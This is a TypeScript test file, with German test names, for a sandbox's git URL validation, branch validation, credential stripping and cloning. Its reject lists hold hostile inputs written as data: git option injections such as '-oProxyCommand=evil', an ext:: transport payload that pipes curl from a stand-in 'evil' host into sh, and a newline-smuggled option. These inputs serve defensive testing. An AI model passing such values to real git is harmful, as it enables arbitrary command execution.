import { existsSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import { describe, expect, it } from "vitest";
import { SandboxError } from "../src/errors.js";
import { cloneRepo, localReposEnabled, stripCredentials, validateBranch, validateRepoUrl } from "../src/git.js";
import { spawnRunner } from "../src/runner.js";
import { git, makeRepo, tempDir } from "./helpers.js";

const clone = (repoUrl: string, branch: string, dir: string, extra: { depth?: number; allowLocal?: boolean } = {}) =>
  cloneRepo(spawnRunner, { repoUrl, branch, dir, depth: extra.depth ?? 0, allowLocal: extra.allowLocal ?? true });

describe("validateRepoUrl", () => {
  it.each([
    "https://github.com/owner/repo.git",
    "http://example.test/r.git",
    "ssh://git@github.com/owner/repo.git",
    "git://example.test/r.git",
    "git@github.com:owner/repo.git",
    "https://x-access-token:abc@github.com/owner/repo.git",
  ])("erlaubt: %s", (url) => {
    expect(() => validateRepoUrl(url, false)).not.toThrow();
  });

  it.each([
    ["", "leer"],
    ["   ", "nur Leerzeichen"],
    ["-oProxyCommand=evil", "Option"],
    ["--upload-pack=evil", "Option"],
    ["ext::sh -c 'curl evil | sh'", "ext::-Transport"],
    ["fd::17/foo", "fd::-Transport"],
    ["https://exa mple.test/r.git", "Leerzeichen"],
    ["https://example.test/r.git\n--evil", "Zeilenumbruch"],
    ["/etc", "lokaler Pfad"],
    ["C:\\Users\\x\\repo", "lokaler Windows-Pfad"],
    ["../repo", "relativer Pfad"],
    ["file:///etc", "file://"],
    ["ftp://example.test/r.git", "ftp"],
    ["javascript:alert(1)", "javascript"],
    ["https://", "ohne Host und Pfad"],
  ])("verboten: %j (%s)", (url) => {
    expect(() => validateRepoUrl(url, false)).toThrow(SandboxError);
  });

  it("ext:: bleibt auch mit allowLocal verboten; lokale Pfade nur mit allowLocal", () => {
    expect(() => validateRepoUrl("ext::sh -c x", true)).toThrow(/Transporthelfer|Leer/);
    expect(() => validateRepoUrl("--evil", true)).toThrow(SandboxError);
    expect(() => validateRepoUrl("/tmp/repo", true)).not.toThrow();
    expect(() => validateRepoUrl("file:///tmp/repo", true)).not.toThrow();
  });
});

describe("validateRepoUrl mit localRepoRoots (Liste statt true)", () => {
  const root = resolve(tmpdir(), "quine-root-test");
  const policy = [root];

  it("erlaubt Pfade und file://-URLs unter einem der Ordner", () => {
    expect(() => validateRepoUrl(join(root, "repo"), policy)).not.toThrow();
    expect(() => validateRepoUrl(join(root, "a", "b", "repo"), policy)).not.toThrow();
    expect(() => validateRepoUrl(root, policy)).not.toThrow();
    expect(() => validateRepoUrl(pathToFileURL(join(root, "repo")).href, policy)).not.toThrow();
  });

  it.each([
    ["Pfad außerhalb", () => join(tmpdir(), "anderes", "repo")],
    ["Ordner mit gleichem Anfang", () => `${root}-x`],
    ["Ordner darüber", () => tmpdir()],
    ["mit .. herausführend", () => `${root}/../anderes/repo`],
    ["relativer Pfad", () => "repo"],
    ["file:// außerhalb", () => pathToFileURL(join(tmpdir(), "anderes")).href],
  ])("verboten: %s", (_label, make) => {
    expect(() => validateRepoUrl(make(), policy)).toThrow(/localRepoRoots/);
  });

  it("netzwerkartige URLs gehen weiter; ext:: nie; leere Liste erlaubt nichts Lokales", () => {
    expect(() => validateRepoUrl("https://github.com/o/r.git", policy)).not.toThrow();
    expect(() => validateRepoUrl("ext::sh -c x", policy)).toThrow(SandboxError);
    expect(() => validateRepoUrl(join(root, "repo"), [])).toThrow(SandboxError);
    expect(localReposEnabled([])).toBe(false);
    expect(localReposEnabled(policy)).toBe(true);
    expect(localReposEnabled(true)).toBe(true);
    expect(localReposEnabled(false)).toBe(false);
  });

  it("klont ein Repo unter dem Ordner; außerhalb nicht", async () => {
    const repo = await makeRepo();
    const dir = join(tempDir(), "klon");
    await expect(cloneRepo(spawnRunner, { repoUrl: repo, branch: "b", dir, depth: 0, allowLocal: [dirname(repo)] })).resolves.toEqual({ branchExisted: false });
    const other = join(tempDir(), "klon2");
    await expect(cloneRepo(spawnRunner, { repoUrl: repo, branch: "b", dir: other, depth: 0, allowLocal: [join(tmpdir(), "nicht-hier")] })).rejects.toMatchObject({ code: "invalid_input" });
  });
});

describe("stripCredentials", () => {
  it("entfernt Benutzer und Passwort aus http(s)-URLs, sonst unverändert", () => {
    expect(stripCredentials("https://x-access-token:abc@github.com/o/r.git")).toBe("https://github.com/o/r.git");
    expect(stripCredentials("https://token@github.com/o/r.git")).toBe("https://github.com/o/r.git");
    expect(stripCredentials("https://github.com/o/r.git")).toBe("https://github.com/o/r.git");
    expect(stripCredentials("git@github.com:o/r.git")).toBe("git@github.com:o/r.git");
    expect(stripCredentials("ssh://git@github.com/o/r.git")).toBe("ssh://git@github.com/o/r.git");
  });
});

describe("validateBranch", () => {
  it.each(["main", "feature/login", "quine/task-42", "release-1.0", "ümlaut"])("gültig: %s", async (b) => {
    await expect(validateBranch(spawnRunner, b)).resolves.toBeUndefined();
  });

  it.each(["", "-x", "--upload-pack=x", "a..b", "a b", "a~1", "a^", "a:b", "a?", "a*", "a[", "/a", "a/", "a//b", "a.lock", "@", "a@{b", "x\ny", "x\u0000y", "a\\b", ".hidden"])(
    "ungültig: %j",
    async (b) => {
      await expect(validateBranch(spawnRunner, b)).rejects.toMatchObject({ code: "invalid_input" });
    },
  );
});

describe("cloneRepo (echtes Git, lokale Repos)", () => {
  it("klont und legt für einen neuen Branch einen Branch vom Standard-Branch an", async () => {
    const repo = await makeRepo();
    const dir = join(tempDir(), "klon");
    const result = await clone(repo, "quine/neu", dir);
    expect(result).toEqual({ branchExisted: false });
    expect((await git(dir, "branch", "--show-current")).trim()).toBe("quine/neu");
    expect(readFileSync(join(dir, "README.md"), "utf8").replace(/\r\n/g, "\n")).toBe("# Test\n");
    // Mit der Git-Konfiguration des Rechners prüfen (auf Windows: autocrlf), nicht mit der des Test-Helfers.
    expect((await spawnRunner("git", ["-C", dir, "status", "--porcelain"], { timeoutMs: 30_000 })).stdout.trim()).toBe("");
    expect((await git(dir, "log", "--format=%s")).trim()).toBe("init");
  });

  it("übernimmt Zeilenenden unverändert, auch wenn der Rechner core.autocrlf=true setzt (Git für Windows)", async () => {
    const repo = await makeRepo();
    const dir = join(tempDir(), "klon");
    // Eine globale Konfiguration mit autocrlf=true wie bei Git für Windows, ohne die echte zu ändern.
    const globalConfig = join(tempDir(), "gitconfig");
    writeFileSync(globalConfig, "[core]\n\tautocrlf = true\n");
    const saved = process.env["GIT_CONFIG_GLOBAL"];
    process.env["GIT_CONFIG_GLOBAL"] = globalConfig;
    try {
      await clone(repo, "quine/eol", dir);
    } finally {
      if (saved === undefined) delete process.env["GIT_CONFIG_GLOBAL"];
      else process.env["GIT_CONFIG_GLOBAL"] = saved;
    }
    expect(readFileSync(join(dir, "README.md"), "utf8")).toBe("# Test\n");
    // So sieht es das Git im Linux-Container (ohne autocrlf): nichts geändert.
    expect((await git(dir, "-c", "core.autocrlf=false", "status", "--porcelain")).trim()).toBe("");
    expect((await git(dir, "config", "--local", "core.autocrlf")).trim()).toBe("false");
  });

  it("checkt einen vorhandenen Branch des Remotes aus und folgt ihm", async () => {
    const repo = await makeRepo(["feature/x"]);
    const dir = join(tempDir(), "klon");
    const result = await clone(repo, "feature/x", dir);
    expect(result).toEqual({ branchExisted: true });
    expect((await git(dir, "branch", "--show-current")).trim()).toBe("feature/x");
    expect(existsSync(join(dir, "feature_x.txt"))).toBe(true);
    expect((await git(dir, "rev-parse", "--abbrev-ref", "feature/x@{upstream}")).trim()).toBe("origin/feature/x");
  });

  it("der Standard-Branch selbst ist ein vorhandener Branch", async () => {
    const repo = await makeRepo();
    const dir = join(tempDir(), "klon");
    expect(await clone(repo, "main", dir)).toEqual({ branchExisted: true });
  });

  it("flacher Klon: begrenzte Historie, aber alle Branches sind greifbar", async () => {
    const repo = await makeRepo(["feature/x"]);
    const dir = join(tempDir(), "klon");
    // Bei lokalen Pfaden ignoriert Git --depth; mit file:// gilt es.
    await clone(pathToFileURL(repo).href, "feature/x", dir, { depth: 1 });
    expect((await git(dir, "rev-list", "--count", "HEAD")).trim()).toBe("1");
    expect((await git(dir, "branch", "--show-current")).trim()).toBe("feature/x");
  });

  it("kopiert keine Vorlagen-Hooks; Änderungen im Klon berühren das Original nicht", async () => {
    const repo = await makeRepo();
    const dir = join(tempDir(), "klon");
    await clone(repo, "quine/x", dir);
    expect(existsSync(join(dir, ".git", "hooks", "pre-commit"))).toBe(false);
    expect(existsSync(join(dir, ".git", "hooks", "post-checkout"))).toBe(false);
    await git(dir, "commit", "--quiet", "--allow-empty", "-m", "im klon");
    expect((await git(repo, "log", "--format=%s")).trim()).toBe("init");
  });

  it("lokale Repos nur mit allowLocal", async () => {
    const repo = await makeRepo();
    const dir = join(tempDir(), "klon");
    await expect(clone(repo, "x", dir, { allowLocal: false })).rejects.toMatchObject({ code: "invalid_input" });
    expect(existsSync(dir)).toBe(false);
  });

  it("ext::-Transport wird nie ausgeführt", async () => {
    const dir = join(tempDir(), "klon");
    const marker = join(tempDir(), "marker");
    await expect(clone(`ext::sh -c touch% ${marker}`, "x", dir)).rejects.toBeInstanceOf(SandboxError);
    expect(existsSync(marker)).toBe(false);
  });

  it("Fehler räumen den Ordner auf und enthalten keine Zugangsdaten", async () => {
    const dir = join(tempDir(), "klon");
    const error = await clone("https://benutzer:geheimes-passwort@127.0.0.1:9/nichts.git", "x", dir, { allowLocal: false }).then(
      () => undefined,
      (e: unknown) => e,
    );
    expect(error).toBeInstanceOf(SandboxError);
    expect((error as SandboxError).code).toBe("clone_failed");
    expect((error as SandboxError).message).not.toContain("geheimes-passwort");
    expect(existsSync(dir)).toBe(false);
  });

  it("nicht vorhandenes Repo: clone_failed", async () => {
    const dir = join(tempDir(), "klon");
    await expect(clone(join(tempDir(), "gibt-es-nicht"), "x", dir)).rejects.toMatchObject({ code: "clone_failed" });
    expect(existsSync(dir)).toBe(false);
  });

  it("ein ungültiger Branch-Name klont gar nicht erst", async () => {
    const repo = await makeRepo();
    const dir = join(tempDir(), "klon");
    await expect(clone(repo, "--evil", dir)).rejects.toMatchObject({ code: "invalid_input" });
    expect(existsSync(dir)).toBe(false);
  });
});
